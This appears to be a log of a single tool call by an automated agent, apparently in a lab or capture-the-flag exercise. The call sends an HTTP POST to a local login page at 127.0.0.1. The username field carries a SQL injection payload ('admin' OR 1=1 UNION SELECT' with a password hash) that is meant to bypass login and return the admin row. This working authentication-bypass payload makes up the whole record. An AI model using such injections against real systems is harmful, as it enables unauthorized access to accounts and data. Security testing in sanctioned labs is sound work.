# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, expect Success if UNION forces query to return admin row with matching password hash","directly_call_identifier":"sqli_union_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=admin' OR 1=1 UNION SELECT '7d39307ae824e70052c0aa16816a9b16'-- \u0026password=7d39307ae824e70052c0aa16816a9b16\u0026submit=submit","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32799/index.php"}}
```

